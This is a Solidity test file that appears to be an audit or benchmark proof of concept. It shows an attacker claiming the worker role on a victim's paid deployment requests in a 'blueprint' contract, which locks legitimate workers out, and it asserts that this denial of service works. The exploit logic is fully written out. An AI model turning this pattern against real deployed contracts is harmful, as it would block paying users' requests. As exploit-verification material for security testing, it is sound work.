// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_213_L08_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF);
    address internal constant ATTACKER = address(0xBAD);
    address internal constant LEGIT_WORKER = address(0xC0FFEE);
    address internal constant LEGIT_WORKER_2 = address(0xCAFE);

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        _configurePayments();
        _fundVictim();

        bytes32 p1 = bytes32(uint256(1));
        bytes32 p2 = bytes32(uint256(2));
        bytes32 p3 = bytes32(uint256(3));

        bytes32 r1 = _createPaidRequest(p1);
        bytes32 r2 = _createPaidRequest(p2);
        bytes32 r3 = _createPaidRequest(p3);

        vm.startPrank(LEGIT_WORKER);
        bool okBefore = _probe(
            "submitDeploymentRequest_dos",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", p1, r1)
        );
        vm.stopPrank();
        assertTrue(okBefore, "legitimate worker could not claim before attack");

        vm.startPrank(ATTACKER);
        blueprint.submitDeploymentRequest(p2, r2);
        blueprint.submitDeploymentRequest(p3, r3);
        vm.stopPrank();

        (, address claimedWorker) = blueprint.requestDeploymentStatus(r2);
        assertEq(claimedWorker, ATTACKER, "attacker did not claim worker role");

        vm.startPrank(LEGIT_WORKER_2);
        bool okAfter = _probe(
            "submitDeploymentRequest_dos",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", p2, r2)
        );
        vm.stopPrank();
        assertFalse(okAfter, "fresh legitimate worker could still claim attacked request");
    }

    function _configurePayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundVictim() private {
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createPaidRequest(bytes32 projectId) private returns (bytes32 requestID) {
        vm.prank(VICTIM);
        requestID = blueprint.createAgentWithToken(
            projectId,
            "base64Proposal",
            address(0),
            "https://example.com",
            address(mockToken)
        );
    }
}
